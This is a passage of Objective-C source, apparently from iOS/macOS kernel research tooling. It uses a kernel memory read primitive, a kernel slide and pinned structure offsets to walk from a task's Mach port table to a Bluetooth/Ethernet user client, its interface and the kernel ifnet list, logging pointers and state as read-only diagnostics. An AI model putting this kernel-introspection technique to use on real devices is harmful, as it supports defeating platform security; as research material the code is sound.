    NSString *xname, NSString **stemOut, int *unitOut)
{
    if (stemOut) *stemOut = @"";
    if (unitOut) *unitOut = -1;
    const char *source = xname.UTF8String;
    if (source == NULL) return NO;
    size_t length = strlen(source);
    if (length < 2 || length > IFNAMSIZ ||
        (source[0] >= '0' && source[0] <= '9')) {
        return NO;
    }
    size_t cursor = length;
    int unit = 0;
    int multiplier = 1;
    while (cursor > 0) {
        char value = source[cursor - 1];
        if (value < '0' || value > '9') break;
        unit += (value - '0') * multiplier;
        if (unit > 1000000) return NO;
        multiplier *= 10;
        cursor--;
    }
    if (cursor == 0 || cursor == length) return NO;
    NSString *stem = [[NSString alloc] initWithBytes:source
        length:cursor encoding:NSUTF8StringEncoding];
    if (stem.length == 0) return NO;
    if (stemOut) *stemOut = stem;
    if (unitOut) *unitOut = unit;
    return YES;
}

static NSDictionary<NSString *, id> *
CNDPhysicalBluetoothSelectorCaptureIfnetLookupJoin(
    NSString *stage, uint64_t ifnet, NSString *expectedBSDName)
{
    _Static_assert(IFNAMSIZ == 16,
        "selector ifnet names require the pinned 16-byte ABI");
    NSMutableDictionary<NSString *, id> *result =
        [NSMutableDictionary dictionary];
    result[@"stage"] = stage ?: @"unknown";
    result[@"readOnly"] = @YES;
    result[@"targetIfnet"] = CNDPhysicalBluetoothBrokerHex(ifnet);
    result[@"expectedBSDName"] = expectedBSDName ?: @"";
    result[@"listTraversalLimit"] = @(CND_BT_SELECTOR_IFNET_LIST_LIMIT);
    result[@"ifnetListLockHeld"] = @NO;
    result[@"ifnetListAtomicSnapshot"] = @NO;
    result[@"claimBoundary"] =
        @"A complete bounded traversal proves the checked read sequence, not an atomic list snapshot; pre/post joins and the independent lifecycle timeline bound concurrent-change ambiguity.";

    NSUInteger readAttempts = 0;
    NSUInteger readSuccesses = 0;
    uint64_t nameRaw = 0;
    uint64_t xnameRaw = 0;
    uint64_t namePointer = 0;
    uint64_t xnamePointer = 0;
    uint64_t linkNextRaw = 0;
    uint64_t linkPreviousRaw = 0;
    uint64_t protoHashCount = 0;
    uint64_t protoHashRaw = 0;
    uint64_t protoHash = 0;
    uint64_t pfInetBucketRaw = 0;
    uint16_t ifnetIndex = 0;
    int16_t ifnetUnit = -1;
    uint16_t ifnetFlags = 0;
    BOOL targetValid = CNDPhysicalBluetoothSelectorKernelObject(ifnet);
    BOOL fieldsRead = targetValid &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            ifnet + CNDPhysicalBluetoothSelectorIfnetNameOffset,
            &nameRaw, &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            ifnet + CNDPhysicalBluetoothSelectorIfnetXNameOffset,
            &xnameRaw, &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            ifnet + CNDPhysicalBluetoothSelectorIfnetLinkNextOffset,
            &linkNextRaw, &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            ifnet + CNDPhysicalBluetoothSelectorIfnetLinkPreviousOffset,
            &linkPreviousRaw, &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadChecked(
            ifnet + CNDPhysicalBluetoothSelectorIfnetIndexOffset,
            &ifnetIndex, sizeof(ifnetIndex),
            &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadChecked(
            ifnet + CNDPhysicalBluetoothSelectorIfnetUnitOffset,
            &ifnetUnit, sizeof(ifnetUnit),
            &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadChecked(
            ifnet + CNDPhysicalBluetoothSelectorIfnetFlagsOffset,
            &ifnetFlags, sizeof(ifnetFlags),
            &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            ifnet +
                CNDPhysicalBluetoothSelectorIfnetProtoHashCountOffset,
            &protoHashCount, &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            ifnet + CNDPhysicalBluetoothSelectorIfnetProtoHashOffset,
            &protoHashRaw, &readAttempts, &readSuccesses);

    if (fieldsRead) {
        protoHash = CNDPhysicalBluetoothSelectorStripDataPointer(
            protoHashRaw);
    }
    BOOL protoHashShapeExact = fieldsRead && protoHashCount == 4 &&
        CNDPhysicalBluetoothSelectorVirtualAddress(protoHash);
    BOOL pfInetBucketRead = protoHashShapeExact &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            protoHash, &pfInetBucketRaw,
            &readAttempts, &readSuccesses);
    BOOL pfInetBucketEmpty = pfInetBucketRead && pfInetBucketRaw == 0;

    char nameBytes[IFNAMSIZ] = {0};
    char xnameBytes[IFNAMSIZ] = {0};
    NSString *name = @"";
    NSString *xname = @"";
    BOOL nameRead = fieldsRead &&
        CNDPhysicalBluetoothSelectorReadIfnetName(
            nameRaw, nameBytes, &name, &namePointer,
            &readAttempts, &readSuccesses);
    BOOL xnameRead = fieldsRead &&
        CNDPhysicalBluetoothSelectorReadIfnetName(
            xnameRaw, xnameBytes, &xname, &xnamePointer,
            &readAttempts, &readSuccesses);
    NSString *reconstructed = nameRead && ifnetUnit >= 0
        ? [NSString stringWithFormat:@"%@%d", name, (int)ifnetUnit]
        : @"";
    BOOL xnameMatches = xnameRead && expectedBSDName.length > 0 &&
        [xname isEqualToString:expectedBSDName];
    BOOL prefixUnitMatches = nameRead && expectedBSDName.length > 0 &&
        [reconstructed isEqualToString:expectedBSDName];
    NSString *parsedStem = @"";
    int parsedUnit = -1;
    BOOL parserValid = CNDPhysicalBluetoothSelectorParseIfunitName(
        expectedBSDName, &parsedStem, &parsedUnit);
    BOOL parserMatchesIfnet = parserValid && nameRead &&
        [parsedStem isEqualToString:name] && parsedUnit == ifnetUnit;
    BOOL parserAmbiguous = parserValid && prefixUnitMatches &&
        !parserMatchesIfnet;

    result[@"targetValid"] = @(targetValid);
    result[@"targetFieldsRead"] = @(fieldsRead);
    result[@"ifNamePointerRaw"] =
        CNDPhysicalBluetoothBrokerHex(nameRaw);
    result[@"ifNamePointer"] =
        CNDPhysicalBluetoothBrokerHex(namePointer);
    result[@"ifXNamePointerRaw"] =
        CNDPhysicalBluetoothBrokerHex(xnameRaw);
    result[@"ifXNamePointer"] =
        CNDPhysicalBluetoothBrokerHex(xnamePointer);
    result[@"ifNameRead"] = @(nameRead);
    result[@"ifName"] = name;
    result[@"ifNameBytes"] = CNDPhysicalBluetoothSelectorDataHex(
        [NSData dataWithBytes:nameBytes length:sizeof(nameBytes)]);
    result[@"ifXNameRead"] = @(xnameRead);
    result[@"ifXName"] = xname;
    result[@"ifXNameBytes"] = CNDPhysicalBluetoothSelectorDataHex(
        [NSData dataWithBytes:xnameBytes length:sizeof(xnameBytes)]);
    result[@"ifIndex"] = @(ifnetIndex);
    result[@"ifUnit"] = @(ifnetUnit);
    result[@"ifFlags"] = @(ifnetFlags);
    result[@"ifFlagsHex"] = [NSString stringWithFormat:@"0x%04x",
        ifnetFlags];
    result[@"ifFlagsMulticast"] = @(
        (ifnetFlags & IFF_MULTICAST) != 0);
    result[@"ifNameUnitReconstruction"] = reconstructed;
    result[@"ifXNameMatchesExpectedBSDName"] = @(xnameMatches);
    result[@"ifNameUnitMatchesExpectedBSDName"] = @(prefixUnitMatches);
    result[@"ifunitParserValid"] = @(parserValid);
    result[@"ifunitParsedStem"] = parsedStem;
    result[@"ifunitParsedUnit"] = @(parsedUnit);
    result[@"ifunitParserMatchesIfnet"] = @(parserMatchesIfnet);
    result[@"ifunitParserAmbiguous"] = @(parserAmbiguous);
    result[@"nameBasedIfreqAddressable"] = @(parserMatchesIfnet);
    result[@"ifProtoHashCount"] = @(protoHashCount);
    result[@"ifProtoHashRaw"] =
        CNDPhysicalBluetoothBrokerHex(protoHashRaw);
    result[@"ifProtoHash"] = CNDPhysicalBluetoothBrokerHex(protoHash);
    result[@"ifProtoHashShapeExact"] = @(protoHashShapeExact);
    result[@"pfInetBucketRead"] = @(pfInetBucketRead);
    result[@"pfInetBucketRaw"] =
        CNDPhysicalBluetoothBrokerHex(pfInetBucketRaw);
    result[@"pfInetProtocolBucketEmpty"] = @(pfInetBucketEmpty);
    result[@"ifLinkNextRaw"] =
        CNDPhysicalBluetoothBrokerHex(linkNextRaw);
    result[@"ifLinkNext"] = CNDPhysicalBluetoothBrokerHex(
        linkNextRaw == 0 ? 0 :
            CNDPhysicalBluetoothSelectorStripDataPointer(linkNextRaw));
    result[@"ifLinkPreviousRaw"] =
        CNDPhysicalBluetoothBrokerHex(linkPreviousRaw);
    result[@"ifLinkPrevious"] = CNDPhysicalBluetoothBrokerHex(
        linkPreviousRaw == 0 ? 0 :
            CNDPhysicalBluetoothSelectorStripDataPointer(linkPreviousRaw));

    uint64_t headAddress =
        CNDPhysicalBluetoothSelectorStaticIfnetHead + g_kernel_slide;
    uint64_t currentRaw = 0;
    BOOL headRead = CNDPhysicalBluetoothSelectorReadU64Checked(
        headAddress, &currentRaw, &readAttempts, &readSuccesses);
    NSMutableSet<NSString *> *visited = [NSMutableSet set];
    NSUInteger visitedCount = 0;
    NSUInteger targetMatches = 0;
    BOOL cycleDetected = NO;
    BOOL malformedPointer = NO;
    BOOL traversalReadFailed = NO;
    while (headRead && currentRaw != 0 &&
           visitedCount < CND_BT_SELECTOR_IFNET_LIST_LIMIT) {
        uint64_t current =
            CNDPhysicalBluetoothSelectorStripDataPointer(currentRaw);
        if (!CNDPhysicalBluetoothSelectorKernelObject(current)) {
            malformedPointer = YES;
            break;
        }
        NSString *key = CNDPhysicalBluetoothBrokerHex(current);
        if ([visited containsObject:key]) {
            cycleDetected = YES;
            break;
        }
        [visited addObject:key];
        visitedCount++;
        if (current == ifnet) targetMatches++;
        uint64_t nextRaw = 0;
        if (!CNDPhysicalBluetoothSelectorReadU64Checked(
                current +
                    CNDPhysicalBluetoothSelectorIfnetLinkNextOffset,
                &nextRaw, &readAttempts, &readSuccesses)) {
            traversalReadFailed = YES;
            break;
        }
        currentRaw = nextRaw;
    }
    BOOL traversalTruncated = headRead && currentRaw != 0 &&
        visitedCount >= CND_BT_SELECTOR_IFNET_LIST_LIMIT &&
        !cycleDetected && !malformedPointer && !traversalReadFailed;
    BOOL traversalEndedAtNull = headRead && currentRaw == 0 &&
        !cycleDetected && !malformedPointer && !traversalReadFailed;
    BOOL membershipExact = traversalEndedAtNull && !traversalTruncated &&
        targetMatches == 1;
    BOOL lookupJoinExact = fieldsRead && nameRead && xnameRead &&
        xnameMatches && prefixUnitMatches && membershipExact;

    result[@"ifnetHeadStatic"] = CNDPhysicalBluetoothBrokerHex(
        CNDPhysicalBluetoothSelectorStaticIfnetHead);
    result[@"ifnetHeadRuntime"] =
        CNDPhysicalBluetoothBrokerHex(headAddress);
    result[@"ifnetHeadRead"] = @(headRead);
    result[@"ifnetListVisitedCount"] = @(visitedCount);
    result[@"ifnetListTargetMatchCount"] = @(targetMatches);
    result[@"ifnetListCycleDetected"] = @(cycleDetected);
    result[@"ifnetListMalformedPointer"] = @(malformedPointer);
    result[@"ifnetListReadFailed"] = @(traversalReadFailed);
    result[@"ifnetListTraversalTruncated"] = @(traversalTruncated);
    result[@"ifnetListTraversalEndedAtNull"] = @(traversalEndedAtNull);
    result[@"ifnetListMembershipExact"] = @(membershipExact);
    result[@"lookupJoinExact"] = @(lookupJoinExact);
    result[@"checkedReadAttempts"] = @(readAttempts);
    result[@"checkedReadSuccesses"] = @(readSuccesses);
    result[@"allCheckedReadsSucceeded"] = @(
        readAttempts > 0 && readAttempts == readSuccesses);
    return [result copy];
}

static NSDictionary<NSString *, id> *
CNDPhysicalBluetoothSelectorCaptureLifecycleSample(
    NSString *stage, uint64_t targetTask, mach_port_name_t targetConnection,
    uint64_t expectedInterfaceObject)
{
    NSMutableDictionary<NSString *, id> *sample =
        [NSMutableDictionary dictionary];
    sample[@"stage"] = stage ?: @"unknown";
    sample[@"timestamp"] = @([[NSDate date] timeIntervalSince1970]);
    sample[@"machAbsoluteTime"] = @(mach_absolute_time());
    sample[@"targetTask"] = CNDPhysicalBluetoothBrokerHex(targetTask);
    sample[@"targetConnection"] = @(targetConnection);
    sample[@"expectedInterfaceObject"] =
        CNDPhysicalBluetoothBrokerHex(expectedInterfaceObject);
    sample[@"readOnly"] = @YES;

    NSUInteger readAttempts = 0;
    NSUInteger readSuccesses = 0;
    offsets_init();
    BOOL offsetsExact =
        off_task_itk_space == 0x310 &&
        off_ipc_space_is_table == 0x48 &&
        off_ipc_entry_ie_object == 0 &&
        off_ipc_port_ip_kobject == 0x50 && sizeof_ipc_entry == 0x18;
    sample[@"offsetsExact"] = @(offsetsExact);

    uint64_t spaceRaw = 0;
    uint64_t space = 0;
    uint64_t tableRaw = 0;
    uint64_t table = 0;
    uint64_t entry = 0;
    uint64_t portObjectRaw = 0;
    uint64_t portObject = 0;
    uint64_t wrapperRaw = 0;
    uint64_t wrapper = 0;
    BOOL portResolved = offsetsExact &&
        CNDPhysicalBluetoothSelectorKernelObject(targetTask) &&
        MACH_PORT_VALID(targetConnection) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            targetTask + off_task_itk_space, &spaceRaw,
            &readAttempts, &readSuccesses);
    if (portResolved) {
        space = CNDPhysicalBluetoothSelectorStripDataPointer(spaceRaw);
        portResolved = CNDPhysicalBluetoothSelectorKernelObject(space) &&
            CNDPhysicalBluetoothSelectorReadU64Checked(
                space + off_ipc_space_is_table, &tableRaw,
                &readAttempts, &readSuccesses);
    }
    if (portResolved) {
        table = CNDPhysicalBluetoothSelectorDecodeSMRPointer(tableRaw);
        uint64_t index = ((uint64_t)targetConnection) >> 8;
        portResolved = CNDPhysicalBluetoothSelectorKernelObject(table) &&
            index <= (UINT64_MAX - table) / sizeof_ipc_entry;
        if (portResolved) {
            entry = table + index * sizeof_ipc_entry;
            portResolved = CNDPhysicalBluetoothSelectorKernelObject(entry) &&
                CNDPhysicalBluetoothSelectorReadU64Checked(
                    entry + off_ipc_entry_ie_object, &portObjectRaw,
                    &readAttempts, &readSuccesses);
        }
    }
    if (portResolved) {
        portObject = CNDPhysicalBluetoothSelectorStripDataPointer(
            portObjectRaw);
        portResolved =
            CNDPhysicalBluetoothSelectorKernelObject(portObject) &&
            CNDPhysicalBluetoothSelectorReadU64Checked(
                portObject + off_ipc_port_ip_kobject, &wrapperRaw,
                &readAttempts, &readSuccesses);
    }
    if (portResolved) {
        wrapper = CNDPhysicalBluetoothSelectorStripDataPointer(wrapperRaw);
        portResolved = CNDPhysicalBluetoothSelectorKernelObject(wrapper);
    }
    sample[@"ipcSpace"] = CNDPhysicalBluetoothBrokerHex(space);
    sample[@"ipcTable"] = CNDPhysicalBluetoothBrokerHex(table);
    sample[@"ipcEntry"] = CNDPhysicalBluetoothBrokerHex(entry);
    sample[@"portObject"] = CNDPhysicalBluetoothBrokerHex(portObject);
    sample[@"ioMachPortWrapperRaw"] =
        CNDPhysicalBluetoothBrokerHex(wrapperRaw);
    sample[@"ioMachPortWrapper"] = CNDPhysicalBluetoothBrokerHex(wrapper);
    sample[@"targetConnectionPortResolved"] = @(portResolved);

    uint64_t wrapperVtableRaw = 0;
    uint64_t wrapperVtable = 0;
    BOOL wrapperExact = portResolved &&
        CNDPhysicalBluetoothSelectorReadExactVtable(
            wrapper,
            CNDPhysicalBluetoothSelectorStaticIOMachPortVtable,
            &readAttempts, &readSuccesses,
            &wrapperVtableRaw, &wrapperVtable);
    sample[@"ioMachPortVtableRaw"] =
        CNDPhysicalBluetoothBrokerHex(wrapperVtableRaw);
    sample[@"ioMachPortVtable"] =
        CNDPhysicalBluetoothBrokerHex(wrapperVtable);
    sample[@"ioMachPortVtableExact"] = @(wrapperExact);

    uint64_t userClientRaw = 0;
    uint64_t userClient = 0;
    BOOL userClientRead = wrapperExact &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            wrapper + CNDPhysicalBluetoothSelectorIOMachPortObjectOffset,
            &userClientRaw, &readAttempts, &readSuccesses);
    if (userClientRead) {
        userClient = CNDPhysicalBluetoothSelectorStripDataPointer(
            userClientRaw);
    }
    uint64_t userClientVtableRaw = 0;
    uint64_t userClientVtable = 0;
    BOOL userClientExact = userClientRead &&
        CNDPhysicalBluetoothSelectorReadExactVtable(
            userClient,
            CNDPhysicalBluetoothSelectorStaticUserClientVtable,
            &readAttempts, &readSuccesses,
            &userClientVtableRaw, &userClientVtable);
    sample[@"userClientRaw"] =
        CNDPhysicalBluetoothBrokerHex(userClientRaw);
    sample[@"userClient"] = CNDPhysicalBluetoothBrokerHex(userClient);
    sample[@"userClientVtableRaw"] =
        CNDPhysicalBluetoothBrokerHex(userClientVtableRaw);
    sample[@"userClientVtable"] =
        CNDPhysicalBluetoothBrokerHex(userClientVtable);
    sample[@"userClientVtableExact"] = @(userClientExact);

    uint32_t userClientServiceState = 0;
    uint64_t providerRaw = 0;
    uint64_t provider = 0;
    uint64_t controllerRaw = 0;
    uint64_t controller = 0;
    uint64_t notificationPortRaw = 0;
    BOOL userClientFieldsRead = userClientExact &&
        CNDPhysicalBluetoothSelectorReadChecked(
            userClient + CNDPhysicalBluetoothSelectorIOServiceStateOffset,
            &userClientServiceState, sizeof(userClientServiceState),
            &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            userClient +
                CNDPhysicalBluetoothSelectorUserClientProviderOffset,
            &providerRaw, &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            userClient +
                CNDPhysicalBluetoothSelectorUserClientControllerOffset,
            &controllerRaw, &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            userClient +
                CNDPhysicalBluetoothSelectorUserClientNotificationPortOffset,
            &notificationPortRaw, &readAttempts, &readSuccesses);
    if (userClientFieldsRead) {
        provider = CNDPhysicalBluetoothSelectorStripDataPointer(providerRaw);
        controller =
            CNDPhysicalBluetoothSelectorStripDataPointer(controllerRaw);
    }
    sample[@"userClientFieldsRead"] = @(userClientFieldsRead);
    sample[@"userClientIOServiceState"] = @(userClientServiceState);
    sample[@"userClientInactive"] = @(
        userClientFieldsRead &&
        (userClientServiceState &
            CNDPhysicalBluetoothSelectorIOServiceInactive) != 0);
    sample[@"provider"] = CNDPhysicalBluetoothBrokerHex(provider);
    sample[@"controllerRaw"] =
        CNDPhysicalBluetoothBrokerHex(controllerRaw);
    sample[@"controller"] = CNDPhysicalBluetoothBrokerHex(controller);
    sample[@"notificationPortRaw"] =
        CNDPhysicalBluetoothBrokerHex(notificationPortRaw);
    sample[@"notificationPortPresent"] = @(
        userClientFieldsRead && notificationPortRaw != 0);

    uint64_t controllerVtableRaw = 0;
    uint64_t controllerVtable = 0;
    BOOL controllerExact = userClientFieldsRead &&
        CNDPhysicalBluetoothSelectorReadExactVtable(
            controller,
            CNDPhysicalBluetoothSelectorStaticControllerVtable,
            &readAttempts, &readSuccesses,
            &controllerVtableRaw, &controllerVtable);
    sample[@"controllerVtableRaw"] =
        CNDPhysicalBluetoothBrokerHex(controllerVtableRaw);
    sample[@"controllerVtable"] =
        CNDPhysicalBluetoothBrokerHex(controllerVtable);
    sample[@"controllerVtableExact"] = @(controllerExact);

    uint32_t controllerServiceState = 0;
    uint64_t interfaceRaw = 0;
    uint64_t interfaceObject = 0;
    uint64_t dataClientRaw = 0;
    BOOL controllerFieldsRead = controllerExact &&
        CNDPhysicalBluetoothSelectorReadChecked(
            controller + CNDPhysicalBluetoothSelectorIOServiceStateOffset,
            &controllerServiceState, sizeof(controllerServiceState),
            &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            controller +
                CNDPhysicalBluetoothSelectorControllerInterfaceOffset,
            &interfaceRaw, &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            controller +
                CNDPhysicalBluetoothSelectorControllerDataClientOffset,
            &dataClientRaw, &readAttempts, &readSuccesses);
    if (controllerFieldsRead) {
        interfaceObject =
            CNDPhysicalBluetoothSelectorStripDataPointer(interfaceRaw);
    }
    sample[@"controllerFieldsRead"] = @(controllerFieldsRead);
    sample[@"controllerIOServiceState"] = @(controllerServiceState);
    sample[@"controllerInactive"] = @(
        controllerFieldsRead &&
        (controllerServiceState &
            CNDPhysicalBluetoothSelectorIOServiceInactive) != 0);
    sample[@"interfaceRaw"] =
        CNDPhysicalBluetoothBrokerHex(interfaceRaw);
    sample[@"interface"] =
        CNDPhysicalBluetoothBrokerHex(interfaceObject);
    sample[@"dataClientRaw"] =
        CNDPhysicalBluetoothBrokerHex(dataClientRaw);
    sample[@"dataClientPresent"] = @(
        controllerFieldsRead && dataClientRaw != 0);

    uint64_t interfaceVtableRaw = 0;
    uint64_t interfaceVtable = 0;
    BOOL interfaceExact = controllerFieldsRead &&
        CNDPhysicalBluetoothSelectorReadExactVtable(
            interfaceObject,
            CNDPhysicalBluetoothSelectorStaticInterfaceVtable,
            &readAttempts, &readSuccesses,
            &interfaceVtableRaw, &interfaceVtable);
    BOOL interfaceIdentityExact = interfaceExact &&
        (expectedInterfaceObject == 0 ||
            interfaceObject == expectedInterfaceObject);
    sample[@"interfaceVtableRaw"] =
        CNDPhysicalBluetoothBrokerHex(interfaceVtableRaw);
    sample[@"interfaceVtable"] =
        CNDPhysicalBluetoothBrokerHex(interfaceVtable);
    sample[@"interfaceVtableExact"] = @(interfaceExact);
    sample[@"interfaceIdentityExact"] = @(interfaceIdentityExact);

    uint32_t interfaceServiceState = 0;
    uint32_t interfaceNetworkState = 0;
    uint64_t ifnetRaw = 0;
    uint64_t ifnet = 0;
    BOOL interfaceFieldsRead = interfaceIdentityExact &&
        CNDPhysicalBluetoothSelectorReadChecked(
            interfaceObject +
                CNDPhysicalBluetoothSelectorIOServiceStateOffset,
            &interfaceServiceState, sizeof(interfaceServiceState),
            &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadChecked(
            interfaceObject +
                CNDPhysicalBluetoothSelectorInterfaceNetworkStateOffset,
            &interfaceNetworkState, sizeof(interfaceNetworkState),
            &readAttempts, &readSuccesses) &&
        CNDPhysicalBluetoothSelectorReadU64Checked(
            interfaceObject +
                CNDPhysicalBluetoothSelectorInterfaceIfnetOffset,
            &ifnetRaw, &readAttempts, &readSuccesses);
    if (interfaceFieldsRead) {
        ifnet = CNDPhysicalBluetoothSelectorStripDataPointer(ifnetRaw);
    }
    sample[@"interfaceFieldsRead"] = @(interfaceFieldsRead);
    sample[@"interfaceIOServiceState"] = @(interfaceServiceState);
    sample[@"interfaceInactive"] = @(
        interfaceFieldsRead &&
        (interfaceServiceState &
            CNDPhysicalBluetoothSelectorIOServiceInactive) != 0);
    sample[@"interfaceNetworkState"] = @(interfaceNetworkState);
    sample[@"interfaceNetworkInactive"] = @(
        interfaceFieldsRead && (interfaceNetworkState & 0x1) != 0);
    sample[@"ifnetRaw"] = CNDPhysicalBluetoothBrokerHex(ifnetRaw);
    sample[@"ifnet"] = CNDPhysicalBluetoothBrokerHex(ifnet);

    uint32_t ifnetReferenceFlags = 0;
    BOOL ifnetFlagsRead = interfaceFieldsRead &&
        CNDPhysicalBluetoothSelectorKernelObject(ifnet) &&
        CNDPhysicalBluetoothSelectorReadChecked(
            ifnet +
                CNDPhysicalBluetoothSelectorIfnetReferenceFlagsOffset,
            &ifnetReferenceFlags, sizeof(ifnetReferenceFlags),
            &readAttempts, &readSuccesses);
    sample[@"ifnetReferenceFlagsRead"] = @(ifnetFlagsRead);
    sample[@"ifnetReferenceFlags"] = @(ifnetReferenceFlags);
    sample[@"ifnetEmbryonic"] = @(
        ifnetFlagsRead &&
        (ifnetReferenceFlags &
            CNDPhysicalBluetoothSelectorIfnetEmbryonic) != 0);
    sample[@"ifnetAttached"] = @(
        ifnetFlagsRead &&
        (ifnetReferenceFlags &
            CNDPhysicalBluetoothSelectorIfnetAttached) != 0);
    sample[@"ifnetDetaching"] = @(
        ifnetFlagsRead &&
        (ifnetReferenceFlags &
            CNDPhysicalBluetoothSelectorIfnetDetaching) != 0);
    sample[@"ifnetReady"] = @(
        ifnetFlagsRead &&
        (ifnetReferenceFlags &
            CNDPhysicalBluetoothSelectorIfnetReady) != 0);

    BOOL chainExact = portResolved && wrapperExact && userClientExact &&
        userClientFieldsRead && controllerExact && controllerFieldsRead &&
        interfaceIdentityExact && interfaceFieldsRead && ifnetFlagsRead;
    sample[@"chainExact"] = @(chainExact);
    sample[@"checkedReadAttempts"] = @(readAttempts);
    sample[@"checkedReadSuccesses"] = @(readSuccesses);
    sample[@"allCheckedReadsSucceeded"] = @(
        readAttempts > 0 && readAttempts == readSuccesses);
    return [sample copy];
}

static NSDictionary<NSString *, id> *
CNDPhysicalBluetoothSelectorSummarizeLifecycleTimeline(
    NSArray<NSDictionary<NSString *, id> *> *timeline)
{
    NSUInteger exactSamples = 0;
    NSUInteger attachedSamples = 0;
    BOOL attachedObserved = NO;
    BOOL transitionObserved = NO;
    NSString *transitionStage = @"";
    NSString *transitionCause = @"no-transition-observed";
    for (NSDictionary<NSString *, id> *sample in timeline) {
        BOOL exact = [sample[@"chainExact"] boolValue];
        if (exact) exactSamples++;
        BOOL attached = [sample[@"ifnetAttached"] boolValue];
        BOOL hadPriorAttachedSample = attachedObserved;
        if (exact && attached) {
            attachedObserved = YES;
            attachedSamples++;
        }
        BOOL inactiveOrDetaching =
            [sample[@"userClientInactive"] boolValue] ||
            [sample[@"controllerInactive"] boolValue] ||
            [sample[@"interfaceInactive"] boolValue] ||
            [sample[@"interfaceNetworkInactive"] boolValue] ||
            [sample[@"ifnetDetaching"] boolValue] || !attached;
        if (!hadPriorAttachedSample || transitionObserved || !exact ||
            !inactiveOrDetaching) continue;
        transitionObserved = YES;
        transitionStage = [sample[@"stage"] isKindOfClass:NSString.class]
            ? sample[@"stage"] : @"unknown";
        if ([sample[@"userClientInactive"] boolValue]) {
            transitionCause = @"user-client-inactive";
        } else if ([sample[@"controllerInactive"] boolValue]) {
            transitionCause = @"controller-inactive";
        } else if ([sample[@"interfaceInactive"] boolValue]) {
            transitionCause = @"interface-ioservice-inactive";
        } else if ([sample[@"interfaceNetworkInactive"] boolValue]) {
            transitionCause = @"interface-network-stack-inactive";
        } else if ([sample[@"ifnetDetaching"] boolValue]) {
            transitionCause = @"ifnet-detaching";
        } else {
            transitionCause = @"ifnet-attached-bit-cleared";
        }
    }
    return @{
        @"sampleCount": @(timeline.count),
        @"exactSampleCount": @(exactSamples),
        @"allSamplesExact": @(
            timeline.count > 0 && exactSamples == timeline.count),
        @"attachedSampleCount": @(attachedSamples),
        @"attachedStateObserved": @(attachedObserved),
        @"transitionObserved": @(transitionObserved),
        @"transitionStage": transitionStage,
        @"transitionCause": transitionCause,
        @"claimBoundary":
            @"A transition requires a prior exact IFRF_ATTACHED sample; raw state without that chronological witness is not classified as a transition.",
    };
}

static io_service_t CNDPhysicalBluetoothSelectorCopyExactInterfaceService(
    uint64_t expectedRegistryID, NSString *expectedBSDName,
    NSMutableDictionary<NSString *, id> *report)
{
    CFMutableDictionaryRef matching =
        IOServiceMatching("IOUserEthernetInterface");
    io_iterator_t iterator = IO_OBJECT_NULL;
    kern_return_t matchingResult = matching
        ? IOServiceGetMatchingServices(MACH_PORT_NULL, matching, &iterator)
        : KERN_RESOURCE_SHORTAGE;
    report[@"createdInterfaceObservationMatchingResult"] = @(
        matchingResult);
    if (matchingResult != KERN_SUCCESS || !MACH_PORT_VALID(iterator)) {
        return IO_OBJECT_NULL;
    }

    io_service_t selected = IO_OBJECT_NULL;
    NSUInteger visited = 0;
    NSUInteger exactMatches = 0;
    for (;;) {
        io_service_t service = IOIteratorNext(iterator);
        if (!MACH_PORT_VALID(service)) break;
        visited++;
        uint64_t registryID = 0;
        kern_return_t registryResult =
            IORegistryEntryGetRegistryEntryID(service, &registryID);
        CFTypeRef bsdNameValue = IORegistryEntryCreateCFProperty(
            service, CFSTR("BSD Name"), kCFAllocatorDefault, 0);
        NSString *bsdName = bsdNameValue &&
            CFGetTypeID(bsdNameValue) == CFStringGetTypeID()
            ? (__bridge NSString *)bsdNameValue : nil;
        BOOL exact = registryResult == KERN_SUCCESS &&
            registryID == expectedRegistryID && expectedBSDName.length > 0 &&
            [bsdName isEqualToString:expectedBSDName];
        if (exact) {
            exactMatches++;
            if (!MACH_PORT_VALID(selected)) {
                selected = service;
            } else {
                (void)IOObjectRelease(service);
            }
        } else {
            (void)IOObjectRelease(service);
        }
        if (bsdNameValue) CFRelease(bsdNameValue);
    }
    (void)IOObjectRelease(iterator);

    report[@"createdInterfaceObservationServicesVisited"] = @(visited);
    report[@"createdInterfaceObservationExactServiceMatches"] = @(
        exactMatches);
    if (exactMatches != 1 && MACH_PORT_VALID(selected)) {
        (void)IOObjectRelease(selected);
        selected = IO_OBJECT_NULL;
    }
    report[@"createdInterfaceObservationServiceMatched"] = @(
        MACH_PORT_VALID(selected));
    report[@"createdInterfaceObservationServiceName"] = @(
        MACH_PORT_VALID(selected) ? selected : 0);
    return selected;
}

static BOOL CNDPhysicalBluetoothSelectorObserveExpectedCallback(
    io_service_t interfaceService, pid_t callerPID,
    uint64_t expectedTarget, NSString *expectedKind,
    NSMutableDictionary<NSString *, id> *report,
    uint64_t *interfaceObjectOut, uint64_t *backingIfnetOut)
{
    if (interfaceObjectOut) *interfaceObjectOut = 0;
    if (backingIfnetOut) *backingIfnetOut = 0;
    NSUInteger readAttempts = 0;
    NSUInteger readSuccesses = 0;
    offsets_init();

    BOOL offsetsExact =
        off_proc_p_proc_ro == 0x18 && off_proc_p_pid == 0x60 &&
        off_proc_ro_pr_task == 0x8 && off_task_itk_space == 0x310 &&
        off_ipc_space_is_table == 0x48 &&
        off_ipc_entry_ie_object == 0 &&
